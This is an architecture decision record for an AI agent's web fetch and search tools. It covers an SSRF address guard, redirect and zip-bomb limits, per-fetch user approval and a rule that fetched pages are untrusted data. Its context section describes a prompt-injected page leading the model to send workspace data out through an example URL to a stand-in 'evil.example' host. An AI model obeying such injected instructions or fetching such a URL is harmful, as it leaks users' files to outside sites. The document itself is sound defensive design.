# ADR-045 — Web fetch and search tools: fetched on our server behind the address guard, searched with the user's Tavily key

- **Status:** Accepted
- **Date:** 2026-12-14
- **Deciders:** project owner

## Context
ADR-014 step 41: the model should read a web page as Markdown (`web_fetch`) and search the web
(`web_search`). Both reach the network, so they are opt-in, as `bash` is.

The danger of a fetch is that **the model picks the URL**. If our server fetches it, a URL like
`http://169.254.169.254/` (the cloud metadata address) or `http://10.0.0.5/` would reach our own network.
ADR-036 §3 already solved this for remote MCP servers with an address guard (`mcp/egress.py`): resolve the
host, refuse it if any address is private, connect to the checked address (so a DNS answer that changes
between check and connect gains nothing), and check every redirect the same way.

The second danger is **leaking data out**: a prompt-injected page can ask the model to fetch
`https://evil.example/?secret=<workspace file>`. A fetch sends anything in its URL to the site.

**How the references do it:**
- **opencode** `tool/plugin/webfetch.ts`: http(s) only, no credentials in the URL, the fragment dropped,
  redirects followed by hand (at most 10) so each hop goes through its permission check, a 5 MB cap,
  a 30 s default timeout, and binary types refused. HTML becomes Markdown with its own streaming converter
  on htmlparser2 (`tool/html-markdown.ts`). Every fetch asks permission (`permission.assert`, per URL).
  `websearch.ts` lets the user pick a provider (Exa, Firecrawl, Parallel, Tavily, TinyFish), each keyed by
  an env var, with a form asking which one on first use.
- **pi** has no fetch or search tool in its core; it leaves them to extensions.

## Decision
**In one line:** `web_fetch` runs on our API server through the ADR-036 address guard and asks the user
before each call; `web_search` calls Tavily with the user's own key; both appear only when the server sets
`AGENTSPACE_ENABLE_WEB_TOOLS` and the session's tool list has them (the `all` preset).

### 1. Where the fetch runs: our server, behind the guard
- `tools/web_fetch.py` uses `GuardedTransport` from `mcp/egress.py` unchanged: every hop is resolved,
  refused if any address is loopback, private, link-local, unique-local, CGNAT or reserved (IPv4 inside
  IPv6 included), and sent to the address that was checked, with the real name kept for `Host` and TLS.
- Redirects are followed in the tool, one at a time (at most 10), each a new guarded request; a redirect to
  a scheme other than http(s) is refused. `trust_env=False`, so no proxy from the environment hides the host.
- Not the sandbox: with the `local` backend there is none, and Daytona's default network allows only
  package registries and git hosts (ADR-035), so most pages would be unreachable from there.

### 2. HTML to Markdown: BeautifulSoup + `markdownify`
- `tools/html_markdown.py` parses with BeautifulSoup's built-in `html.parser` (no C library), drops tags a
  reader never sees (`script`, `style`, `noscript`, `iframe`, `svg`, `form`, …) and the `<head>` (keeping
  the title), makes links and images absolute, and lets `markdownify` (MIT) write ATX headings and `-`
  bullets. It runs on a worker thread, since a big page is CPU work.

### 3. Limits and content types
- At most **5 MB** is downloaded (the stream stops there and the result says the page was cut), within
  **30 s** for the whole fetch, redirects included.
- **Zip bombs:** the 5 MB counts unzipped bytes, and no step may hold more. httpx unzips each network chunk
  whole (a 64 KB gzip chunk can become ~64 MB), so the tool reads the raw bytes and unzips them itself with
  `zlib`, never asking for more than the room left; the zipped bytes are capped at 5 MB too. It asks only for
  `gzip, deflate` and refuses any other `Content-Encoding` (`br`, `zstd`), which it can't unzip within a limit.
- HTML and XHTML become Markdown. `text/*`, JSON, XML, YAML, TOML and `+json`/`+xml` types come back as
  they are. Everything else (images, PDF, video, `application/octet-stream`) is refused with its type named.
  With no `Content-Type`, a NUL byte in the first 1 KB means binary.
- The model sees at most **50 KB** (the `read` tool's cap). A longer page is saved whole to
  `.agentspace/web/<host>-<id>.md` in the workspace, and the result says to `read` it with an offset.
- A 4xx/5xx answer, a name that doesn't resolve, a timeout and a blocked address are tool errors that say so.
  Not retried: the model decides whether to try again.

### 4. Search provider: Tavily, with the user's own key (ADR-026)
- One REST call, `POST https://api.tavily.com/search` with `Authorization: Bearer <key>`, up to 10 results
  (title, URL, snippet). One provider, not opencode's menu: Tavily has a plain JSON API and a free plan.
- The key is saved like the model key, in `provider_keys` under the name `tavily` (no migration: the
  table is keyed by any provider name). `/provider-keys` lists it after the model providers with
  `purpose: "search"`; the page marks it optional. Saving checks it with `GET /usage`, which spends nothing.
- The worker reads the key when a run starts (`session/keys.read_key`), only when the tools are on.
  **No key** (or one that can't be decrypted any more): the tool still shows, and each call is a tool error
  saying to add one in Settings → API keys and not to search again until the user has.
- Errors say what to do: 401/403 replace the key, 429 wait, 432/433 the plan's limit, 5xx try again.

### 5. Switching them on, and approval (ADR-039)
- `AGENTSPACE_ENABLE_WEB_TOOLS` (default `false`) gates both, with either backend, since the fetch leaves
  from our server. A session stores its expanded tool names, and the two are in the `all` preset only
  (not `coding` or `read_only`), so existing sessions don't gain them.
- **`web_fetch` asks every time** (`needs_approval = True`, "always allow" for the session as for `bash`):
  its URL can carry workspace data to any site. The card shows the full URL.
- **`web_search` doesn't ask:** the query goes only to the provider the user chose, and changes nothing.
- The tool's prompt guideline says fetched pages are untrusted data, never instructions.

## Alternatives considered
- **Fetch inside the sandbox** (`curl` through `bash`): no guard needed there, but no sandbox with the
  `local` backend, and Daytona's default network blocks most sites.
- **Our own HTML parser** (as opencode does): the most control over output size, but a lot of code;
  `markdownify` is small and does the job.
- **A server-wide search key** in `.env`: simplest, but the operator pays for every user's searches,
  against ADR-026.
- **Exa's keyless MCP endpoint** (opencode's default): no key at all, but a shared rate limit for every
  user of our server and an MCP round trip for one search.
- **Fetch without asking:** smoother, but one injected page could send the workspace out.

## Consequences
- The address guard now serves two callers; it still lives in `mcp/egress.py`. Move it to a shared module if
  a third appears.
- Adding a search provider means a key name, a label and a check in `api/provider_keys.py`, and a branch in
  `tools/web_search.py`.
- Every fetch is one question to the user unless they allow `web_fetch` for the session.
